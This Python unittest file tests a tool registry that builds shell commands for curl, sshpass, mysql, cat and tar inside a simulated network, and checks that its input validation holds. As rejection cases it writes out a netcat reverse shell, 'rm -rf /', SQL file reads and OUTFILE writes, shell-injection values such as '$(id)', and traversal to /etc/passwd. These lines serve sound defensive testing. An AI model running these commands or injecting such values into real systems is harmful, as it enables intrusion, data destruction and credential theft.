"""Benign tool registry (parse/validate/build per tool) and Action delegation. No Docker, no network."""
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from backend.attack.blocks.Action import Action
from backend.compiler.dsl import to_dsl
from backend.tools import registry
from backend.tools.registry import ToolContext
from tests.support import load_fixture

BENIGN = ["browse", "download", "ssh-command", "db-query", "edit-file", "read-file", "list-dir",
          "run-script", "archive"]
NETWORK_TOOLS = {
    "browse": "172.30.0.12 /policies.html",
    "download": "http://172.30.0.12/reports/q3.html",
    "ssh-command": "alice@fileserver alice-Pass1 -- ls -la",
    "db-query": "db alice alice-Pass1 -- SELECT * FROM employees",
}


class RegistryTestBase(unittest.TestCase):
    def setUp(self):
        self.dsl = to_dsl(load_fixture("envs/benign_demo.json"))
        self.ctx = ToolContext(dsl=self.dsl, user="alice")

    def ok(self, tool, args, ctx=None):
        res = registry.construct(tool, args, ctx or self.ctx)
        self.assertTrue(res["ok"], res)
        return res["command"]

    def rejected(self, tool, args, ctx=None):
        res = registry.construct(tool, args, ctx or self.ctx)
        self.assertFalse(res["ok"], res)
        self.assertTrue(res["error"])
        return res["error"]


class RegistryApiTest(RegistryTestBase):
    def test_names_and_kinds(self):
        self.assertEqual(sorted(registry.names()), sorted(BENIGN))
        self.assertEqual(sorted(registry.names("benign")), sorted(BENIGN))
        self.assertEqual(registry.names("attack"), [])

    def test_get(self):
        spec = registry.get("browse")
        self.assertEqual((spec.name, spec.kind), ("browse", "benign"))
        self.assertIn("curl", spec.required_binaries)
        self.assertIsNone(registry.get("nmap"))

    def test_describe(self):
        rows = registry.describe(["browse", "read-file"])
        self.assertEqual([r[0] for r in rows], ["browse", "read-file"])
        self.assertEqual(rows[0][1], "<host-or-ip>[:port] [path]")
        self.assertTrue(all(len(r) == 3 and r[2] for r in rows))
        with self.assertRaises(KeyError):
            registry.describe(["nmap"])

    def test_every_spec_has_args_format_and_description(self):
        for name in BENIGN:
            spec = registry.get(name)
            self.assertTrue(spec.args_format and spec.description, name)

    def test_unknown_tool(self):
        self.assertIn("not an available tool", self.rejected("nmap", "-sV 1.2.3.4"))

    def test_empty_args(self):
        for tool in BENIGN:
            self.rejected(tool, "  ")

    def test_unbalanced_quote_is_error_not_exception(self):
        self.rejected("browse", "intranet 'oops")


class ContextFromEnvTest(unittest.TestCase):
    def test_no_project(self):
        with mock.patch.dict(os.environ, {}, clear=False):
            os.environ.pop("CYBLOCKS_PROJECT", None)
            ctx = registry.context_from_env(user="alice")
        self.assertIsNone(ctx.dsl)
        self.assertEqual(ctx.user, "alice")

    def test_project_loads_dsl(self):
        dsl = {"networks": []}
        with mock.patch.dict(os.environ, {"CYBLOCKS_PROJECT": "p1"}), \
                mock.patch("backend.experiment.targets.load_dsl", return_value=dsl) as load:
            ctx = registry.context_from_env()
        load.assert_called_once_with("p1")
        self.assertIs(ctx.dsl, dsl)
        self.assertIsNone(ctx.user)

    def test_project_without_compiled_dsl(self):
        from backend.experiment.targets import TargetError
        with mock.patch.dict(os.environ, {"CYBLOCKS_PROJECT": "p1"}), \
                mock.patch("backend.experiment.targets.load_dsl", side_effect=TargetError("x")):
            self.assertIsNone(registry.context_from_env().dsl)


class NetworkTargetTest(RegistryTestBase):
    def test_in_env_targets_accepted(self):
        for tool, args in NETWORK_TOOLS.items():
            self.ok(tool, args)

    def test_name_or_ip_in_subnet(self):
        self.ok("browse", "intranet")
        self.ok("browse", "172.30.0.99")

    def test_out_of_env_rejected(self):
        self.rejected("browse", "8.8.8.8")
        self.rejected("browse", "example.com")
        self.rejected("browse", "172.31.0.5")
        self.rejected("browse", "unknown-host")
        self.rejected("download", "http://8.8.8.8/x")
        self.rejected("ssh-command", "alice@evil.example alice-Pass1 -- ls")
        self.rejected("db-query", "1.1.1.1 alice pw -- SELECT 1")

    def test_no_dsl_rejects_every_network_tool(self):
        ctx = ToolContext(dsl=None, user="alice")
        for tool, args in NETWORK_TOOLS.items():
            self.assertIn("no environment context", self.rejected(tool, args, ctx))

    def test_local_tools_work_without_dsl(self):
        self.ok("read-file", "notes.txt", ToolContext(dsl=None, user="alice"))


class BrowseTest(RegistryTestBase):
    def test_build(self):
        self.assertEqual(
            self.ok("browse", "intranet /policies.html"),
            "curl -sS -o /dev/null -w '%{http_code} %{size_download}\\n' http://intranet/policies.html")
        self.assertTrue(self.ok("browse", "172.30.0.12").endswith("http://172.30.0.12/"))

    def test_host_with_port(self):
        for args, url in [("172.30.0.12:8080", "http://172.30.0.12:8080/"),
                          ("intranet:8080 /login.action", "http://intranet:8080/login.action"),
                          ("172.30.0.12:80 /", "http://172.30.0.12:80/"),
                          ("intranet:1", "http://intranet:1/"),
                          ("intranet:65535", "http://intranet:65535/"),
                          ("intranet:08080", "http://intranet:8080/")]:
            self.assertTrue(self.ok("browse", args).endswith(url), args)

    def test_bad_port_or_host_rejected(self):
        for bad in ["intranet:", "intranet:0", "intranet:65536", "intranet:http", "intranet:-1", "intranet:+80",
                    "intranet:80:81", "intranet:８０", "8.8.8.8:8080", "unknown-host:8080", ":8080",
                    "'intranet:80;id'"]:
            self.rejected("browse", bad)

    def test_usage_error_mentions_port(self):
        self.assertIn("<host-or-ip>[:port] [path]", self.rejected("browse", "a b c"))

    def test_injection(self):
        for bad in ["intranet /a b", "'intranet; id'", "'intranet$(id)'", "intranet/../x"]:
            self.rejected("browse", bad)  # host must be an env host or IP
        for path, quoted in [("'/x;id'", "'http://intranet/x;id'"), ("'/$(id)'", "'http://intranet/$(id)'"),
                             ("'/`id`'", "'http://intranet/`id`'"),
                             ("\"/a'b\"", "'http://intranet/a'\"'\"'b'")]:
            self.assertTrue(self.ok("browse", f"intranet {path}").endswith(quoted), path)


class DownloadTest(RegistryTestBase):
    def test_build(self):
        self.assertEqual(self.ok("download", "http://intranet/reports/q3.html /tmp/q3.html"),
                         "curl -sS -o /tmp/q3.html http://intranet/reports/q3.html")

    def test_default_dest_in_tmp(self):
        self.assertEqual(self.ok("download", "http://intranet/reports/q3.html"),
                         "curl -sS -o /tmp/q3.html http://intranet/reports/q3.html")

    def test_relative_dest_in_home(self):
        self.assertIn("-o /home/alice/q3.html", self.ok("download", "http://intranet/q3.html q3.html"))

    def test_http_only(self):
        self.rejected("download", "ftp://fileserver/secret.txt")
        self.rejected("download", "https://intranet/x")
        self.rejected("download", "file:///etc/passwd")
        self.rejected("download", "intranet/x")

    def test_malformed_url_is_error_not_exception(self):
        self.rejected("download", "http://[::1/x")
        self.rejected("download", "http://intranet:notaport/x")

    def test_dest_path_rule(self):
        self.rejected("download", "http://intranet/x /etc/cron.d/x")
        self.rejected("download", "http://intranet/x ../../etc/x")

    def test_injection(self):
        cmd = self.ok("download", "'http://intranet/a;id' /tmp/o")
        self.assertIn("'http://intranet/a;id'", cmd)
        cmd = self.ok("download", "http://intranet/x '/tmp/a;id'")
        self.assertIn("'/tmp/a;id'", cmd)


class SshCommandTest(RegistryTestBase):
    def test_build(self):
        self.assertEqual(
            self.ok("ssh-command", "alice@fileserver alice-Pass1 -- ls -la /srv/share"),
            "sshpass -p alice-Pass1 ssh -o StrictHostKeyChecking=no -o ConnectTimeout=10 "
            "alice@fileserver 'ls -la /srv/share'")

    def test_allowlist(self):
        for cmd in ["ls", "cat /etc/hostname", "df -h", "uptime", "ps aux", "tail -n 5 f", "grep x f",
                    "wc -l f", "mkdir d", "touch f", "echo hi"]:
            self.ok("ssh-command", f"alice@fileserver pw -- {cmd}")
        for cmd in ["rm -rf /", "bash -i", "nc -e /bin/sh 1.2.3.4 4444", "python3 -c 1", "sudo ls"]:
            self.rejected("ssh-command", f"alice@fileserver pw -- {cmd}")

    def test_metacharacters(self):
        for meta in [";", "&", "|", "$", "`", "<", ">", "(", ")", "\n"]:
            self.rejected("ssh-command", f"alice@fileserver pw -- ls {meta} id")
        self.rejected("ssh-command", "alice@fileserver pw -- ls $(id)")
        self.rejected("ssh-command", "alice@fileserver pw -- ls `id`")
        self.rejected("ssh-command", "alice@fileserver pw -- echo hi && id")

    def test_quotes_in_remote_command_stay_quoted(self):
        cmd = self.ok("ssh-command", "alice@fileserver pw -- echo \"it's\"")
        self.assertIn("'echo \"it'\"'\"'s\"'", cmd)

    def test_password_quoted(self):
        cmd = self.ok("ssh-command", "alice@fileserver 'p w;$(id)' -- ls")
        self.assertIn("-p 'p w;$(id)' ssh", cmd)

    def test_dash_user_rejected(self):
        self.rejected("ssh-command", "-Fx@fileserver pw -- ls")
        self.rejected("ssh-command", "-oProxyCommand=id@fileserver pw -- ls")

    def test_bad_user(self):
        self.rejected("ssh-command", "'al;ice'@fileserver pw -- ls")
        self.rejected("ssh-command", "fileserver pw -- ls")

    def test_missing_pieces(self):
        self.rejected("ssh-command", "alice@fileserver pw")
        self.rejected("ssh-command", "alice@fileserver -- ls")
        self.rejected("ssh-command", "alice@fileserver pw --")


class DbQueryTest(RegistryTestBase):
    def test_build(self):
        self.assertEqual(self.ok("db-query", "db alice alice-Pass1 -- SELECT * FROM employees"),
                         "mysql -h db -u alice -palice-Pass1 -e 'SELECT * FROM employees'")

    def test_allowed_statements_case_insensitive(self):
        for sql in ["select 1", "SHOW TABLES", "describe employees", "insert into t values (1)",
                    "UPDATE t SET a=1", "SELECT 1;"]:
            self.ok("db-query", f"db alice pw -- {sql}")

    def test_rejects(self):
        for sql in ["DROP TABLE employees", "DELETE FROM t", "GRANT ALL ON *.* TO x", "SELECT 1; DROP TABLE t",
                    "SELECT 1;;", "SELECT 1 -- x", "SELECT /* x */ 1", "SELECT * INTO OUTFILE '/tmp/x' FROM t",
                    "select load_file('/etc/passwd')", "SELECT 1 INTO  outfile '/x'", "", "SELECTX 1",
                    "CREATE USER a"]:
            self.rejected("db-query", f"db alice pw -- {sql}")

    def test_mysql_client_commands_and_hash_comments(self):
        for sql in ["SELECT 1 \\! id", "SELECT 1\n\\! id", "SELECT 1 \\. /etc/passwd", "SELECT 1 # x"]:
            self.rejected("db-query", f"db alice pw -- {sql}")

    def test_dash_user_rejected(self):
        self.rejected("db-query", "db -p pw -- SELECT 1")

    def test_quotes_in_sql(self):
        cmd = self.ok("db-query", "db alice pw -- SELECT * FROM employees WHERE name = 'x'")
        self.assertIn("-e 'SELECT * FROM employees WHERE name = '\"'\"'x'\"'\"''", cmd)

    def test_password_quoted(self):
        self.assertIn("-p'a b;id'", self.ok("db-query", "db alice 'a b;id' -- SELECT 1"))

    def test_missing_pieces(self):
        self.rejected("db-query", "db alice pw")
        self.rejected("db-query", "db alice -- SELECT 1")


class PathToolsTest(RegistryTestBase):
    def test_read_and_list(self):
        self.assertEqual(self.ok("read-file", "/home/alice/notes.txt"), "cat /home/alice/notes.txt")
        self.assertEqual(self.ok("read-file", "notes.txt"), "cat /home/alice/notes.txt")
        self.assertEqual(self.ok("read-file", "/tmp/x"), "cat /tmp/x")
        self.assertEqual(self.ok("list-dir", "/home/alice"), "ls -la /home/alice")
        self.assertEqual(self.ok("list-dir", "docs/../docs"), "ls -la /home/alice/docs")
        self.assertEqual(self.ok("list-dir", "/tmp"), "ls -la /tmp")

    def test_escapes_rejected(self):
        for tool in ("read-file", "list-dir"):
            for p in ["../bob/notes.txt", "../../etc/passwd", "/etc/passwd", "/home/bob/x", "/home/alice2/x",
                      "/home", "/tmp/../etc/passwd", "/home/alice/../bob/x", "/"]:
                self.rejected(tool, p)

    def test_no_user_only_tmp(self):
        ctx = ToolContext(dsl=self.dsl, user=None)
        self.ok("read-file", "/tmp/x", ctx)
        self.rejected("read-file", "/home/alice/x", ctx)
        self.rejected("read-file", "notes.txt", ctx)

    def test_explicit_home(self):
        ctx = ToolContext(dsl=self.dsl, user="alice", home="/home/alice")
        self.assertEqual(self.ok("read-file", "n", ctx), "cat /home/alice/n")

    def test_injection_quoted(self):
        self.assertEqual(self.ok("read-file", "'/tmp/a;id'"), "cat '/tmp/a;id'")
        self.assertEqual(self.ok("read-file", "'/tmp/$(id)'"), "cat '/tmp/$(id)'")
        self.assertEqual(self.ok("read-file", "'/tmp/`id`'"), "cat '/tmp/`id`'")
        self.assertEqual(self.ok("read-file", "\"/tmp/it's\""), "cat '/tmp/it'\"'\"'s'")

    def test_extra_args_rejected(self):
        self.rejected("read-file", "/tmp/a /tmp/b")

    def test_bad_user_name_in_ctx(self):
        self.rejected("read-file", "x", ToolContext(dsl=self.dsl, user="al ice;id"))


class EditFileTest(RegistryTestBase):
    def test_build(self):
        self.assertEqual(self.ok("edit-file", "notes.txt -- call bob"),
                         "printf '%s\\n' 'call bob' >> /home/alice/notes.txt")

    def test_injection_in_text(self):
        for text in ["a; rm -rf /", "$(id)", "`id`", "it's", "\"q\"", "a\nb"]:
            cmd = self.ok("edit-file", f"/tmp/n -- {text}")
            self.assertTrue(cmd.startswith("printf '%s\\n' '"), cmd)
            self.assertTrue(cmd.endswith(">> /tmp/n"))
        self.assertEqual(self.ok("edit-file", "/tmp/n -- it's"), "printf '%s\\n' 'it'\"'\"'s' >> /tmp/n")

    def test_path_rule(self):
        self.rejected("edit-file", "/etc/passwd -- x")
        self.rejected("edit-file", "../bob/x -- x")

    def test_missing_text(self):
        self.rejected("edit-file", "/tmp/n")
        self.rejected("edit-file", "/tmp/n --")
        self.rejected("edit-file", "-- text")


class ArchiveTest(RegistryTestBase):
    def test_build(self):
        self.assertEqual(self.ok("archive", "docs /tmp/docs.tgz"), "tar czf /tmp/docs.tgz /home/alice/docs")

    def test_path_rule(self):
        self.rejected("archive", "/etc /tmp/x.tgz")
        self.rejected("archive", "docs /etc/x.tgz")
        self.rejected("archive", "../bob /tmp/x.tgz")

    def test_injection(self):
        self.assertEqual(self.ok("archive", "'/tmp/a;id' '/tmp/o b.tgz'"), "tar czf '/tmp/o b.tgz' '/tmp/a;id'")

    def test_needs_two_args(self):
        self.rejected("archive", "docs")
        self.rejected("archive", "docs /tmp/a /tmp/b")


class RunScriptTest(RegistryTestBase):
    def test_build_shape(self):
        for name, extra in [("wordcount", ""), ("csv-summary", ""), ("log-grep", " ERROR")]:
            cmd = self.ok("run-script", f"{name} /tmp/f{extra}")
            self.assertTrue(cmd.startswith("python3 -c '"), cmd)
            self.assertIn("/tmp/f", cmd)

    def test_snippets_actually_run(self):
        import shlex
        import subprocess
        import sys
        with tempfile.TemporaryDirectory() as d:
            txt, csv = Path(d) / "a.txt", Path(d) / "a.csv"
            txt.write_text("one two\nthree ERROR x\n")
            csv.write_text("a,b\n1,2\n3,4\n")
            ctx = ToolContext(dsl=self.dsl, user="u", home=d)  # d is the user's home for this test

            def run(args):
                res = registry.construct("run-script", args, ctx)
                self.assertTrue(res["ok"], res)
                argv = shlex.split(res["command"])
                argv[0] = sys.executable
                return subprocess.run(argv, capture_output=True, text=True).stdout.strip()

            self.assertEqual(run("wordcount a.txt"), "5")
            self.assertIn("2", run("csv-summary a.csv"))
            self.assertEqual(run("log-grep a.txt ERROR"), "three ERROR x")

    def test_pattern_never_spliced_into_code(self):
        cmd = self.ok("run-script", "log-grep /tmp/f 'x\"); import os; os.system(\"id'")
        head, _, tail = cmd.partition("' /tmp/f ")
        self.assertNotIn("os.system", head)
        self.assertIn("os.system", tail)

    def test_unknown_script_and_args(self):
        self.rejected("run-script", "rm /tmp/f")
        self.rejected("run-script", "wordcount")
        self.rejected("run-script", "wordcount /tmp/a /tmp/b")
        self.rejected("run-script", "log-grep /tmp/f")
        self.rejected("run-script", "wordcount /etc/passwd")
        self.rejected("run-script", "wordcount ../bob/x")


class ActionDelegationTest(RegistryTestBase):
    def action(self, tool, **props):
        return Action("a1", "Action", {"tool": tool, **props})

    def test_benign_tool_delegates(self):
        act = self.action("read-file", user="alice")
        with mock.patch("backend.tools.registry.context_from_env",
                        return_value=ToolContext(dsl=self.dsl, user="alice")) as cfe:
            res = act.construct("notes.txt")
        cfe.assert_called_once_with(user="alice")
        self.assertEqual(res, {"ok": True, "command": "cat /home/alice/notes.txt"})

    def test_benign_rejection_passes_through(self):
        act = self.action("read-file", user="alice")
        with mock.patch("backend.tools.registry.context_from_env",
                        return_value=ToolContext(dsl=self.dsl, user="alice")):
            res = act.construct("/etc/passwd")
        self.assertFalse(res["ok"])

    def test_legacy_tools_unchanged(self):
        self.assertEqual(self.action("nmap").construct(" -sV 10.0.0.1 "), {"ok": True, "command": "nmap -sV 10.0.0.1"})
        self.assertEqual(self.action("curl").construct("http://x"), {"ok": True, "command": "curl http://x"})
        self.assertFalse(self.action("curl").construct("  ")["ok"])
        self.assertIn("not an available tool", self.action("rm").construct("-rf /")["error"])


if __name__ == "__main__":
    unittest.main()
